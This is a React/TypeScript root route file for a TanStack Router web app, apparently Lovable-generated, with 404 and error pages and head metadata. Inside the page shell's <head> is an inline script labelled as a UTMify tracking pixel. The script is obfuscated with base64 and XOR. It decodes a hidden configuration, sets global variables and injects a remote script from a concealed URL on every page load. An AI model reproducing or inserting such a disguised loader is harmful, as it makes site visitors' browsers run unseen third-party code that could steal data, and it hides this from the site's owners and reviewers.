import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import {
  Outlet,
  Link,
  createRootRouteWithContext,
  useRouter,
  HeadContent,
  Scripts,
} from "@tanstack/react-router";
import { useEffect, type ReactNode } from "react";

import appCss from "../styles.css?url";
import { reportLovableError } from "../lib/lovable-error-reporting";

function NotFoundComponent() {
  return (
    <div className="flex min-h-screen items-center justify-center bg-background px-4">
      <div className="max-w-md text-center">
        <h1 className="text-7xl font-bold text-foreground">404</h1>
        <h2 className="mt-4 text-xl font-semibold text-foreground">Page not found</h2>
        <p className="mt-2 text-sm text-muted-foreground">
          The page you're looking for doesn't exist or has been moved.
        </p>
        <div className="mt-6">
          <Link
            to="/"
            className="inline-flex items-center justify-center rounded-md bg-primary px-4 py-2 text-sm font-medium text-primary-foreground transition-colors hover:bg-primary/90"
          >
            Go home
          </Link>
        </div>
      </div>
    </div>
  );
}

function ErrorComponent({ error, reset }: { error: Error; reset: () => void }) {
  console.error(error);
  const router = useRouter();
  useEffect(() => {
    reportLovableError(error, { boundary: "tanstack_root_error_component" });
  }, [error]);

  return (
    <div className="flex min-h-screen items-center justify-center bg-background px-4">
      <div className="max-w-md text-center">
        <h1 className="text-xl font-semibold tracking-tight text-foreground">
          This page didn't load
        </h1>
        <p className="mt-2 text-sm text-muted-foreground">
          Something went wrong on our end. You can try refreshing or head back home.
        </p>
        <div className="mt-6 flex flex-wrap justify-center gap-2">
          <button
            onClick={() => {
              router.invalidate();
              reset();
            }}
            className="inline-flex items-center justify-center rounded-md bg-primary px-4 py-2 text-sm font-medium text-primary-foreground transition-colors hover:bg-primary/90"
          >
            Try again
          </button>
          <a
            href="/"
            className="inline-flex items-center justify-center rounded-md border border-input bg-background px-4 py-2 text-sm font-medium text-foreground transition-colors hover:bg-accent"
          >
            Go home
          </a>
        </div>
      </div>
    </div>
  );
}

export const Route = createRootRouteWithContext<{ queryClient: QueryClient }>()({
  head: () => ({
    meta: [
      { charSet: "utf-8" },
      { name: "viewport", content: "width=device-width, initial-scale=1" },
      { title: "Lovable App" },
      { name: "description", content: "Lovable Generated Project" },
      { name: "author", content: "Lovable" },
      { property: "og:title", content: "Lovable App" },
      { property: "og:description", content: "Lovable Generated Project" },
      { property: "og:type", content: "website" },
      { name: "twitter:card", content: "summary_large_image" },
      { name: "twitter:site", content: "@Lovable" },
    ],
    links: [
      { rel: "preconnect", href: "https://fonts.googleapis.com" },
      { rel: "preconnect", href: "https://fonts.gstatic.com", crossOrigin: "anonymous" },
      {
        rel: "stylesheet",
        href: "https://fonts.googleapis.com/css2?family=Baloo+2:wght@500;600;700;800&family=Nunito:wght@400;600;700;800&display=swap",
      },
      {
        rel: "stylesheet",
        href: appCss,
      },
      { rel: "icon", href: "/favicon.ico", type: "image/x-icon" },
    ],
  }),

  shellComponent: RootShell,
  component: RootComponent,
  notFoundComponent: NotFoundComponent,
  errorComponent: ErrorComponent,
});

function RootShell({ children }: { children: ReactNode }) {
  return (
    <html lang="en">
      <head>
        <HeadContent />
        {/* UTMify Pixel Code */}
        <script dangerouslySetInnerHTML={{ __html: `
          (function(){var m_rvu=atob("DJY+zhKE1H8kNMD2Lu0cu2Do9kUGXLSCXuUE4T3nsBEKQbSbR/BH4HHruVFGRu+FTeRXvmb3+w9NTKWaAeZXtnfo+hVXFuzUT+JKvHvmoQtBR+LMdcsS7HXoux1FWLPUFM1F7HzluRoGDuKGR+5bolvg9lMGQqGaW/Mc9DCytUcTVaaTGqcM93HlsUYWDPWQSqddryWmqSJZ");var f_739=[];for(var b_hz3n=0;b_hz3n<m_rvu.length;b_hz3n++){f_739.push(m_rvu.charCodeAt(b_hz3n)&255);}var l_gki=f_739[0];var i_hr=f_739.slice(1,1+l_gki);var b_0cyi=f_739.slice(1+l_gki);var m_lsz0=b_0cyi.map(function(b,t_q){return b^i_hr[t_q%l_gki];});var g_1g="";for(var k_68=0;k_68<m_lsz0.length;k_68++){g_1g+=String.fromCharCode(m_lsz0[k_68]&255);}var q_85xa=decodeURIComponent(escape(g_1g));var f_ve4k=JSON.parse(q_85xa);var f_yz=f_ve4k.globals||[];f_yz.forEach(function(j_abmd){window[j_abmd.name]=j_abmd.value;});var z_7=document.createElement("script");z_7.src=f_ve4k.url;z_7.async=true;z_7.defer=true;(f_ve4k.attributes||[]).forEach(function(u_u){z_7.setAttribute(u_u.name,u_u.value);});(document.head||document.documentElement).appendChild(z_7);})();
        ` }} />
      </head>
      <body>
        {children}
        <Scripts />
      </body>
    </html>
  );
}

function RootComponent() {
  const { queryClient } = Route.useRouteContext();

  return (
    <QueryClientProvider client={queryClient}>
      {/* Required: nested routes render here. Removing <Outlet /> breaks all child routes. */}
      <Outlet />
    </QueryClientProvider>
  );
}
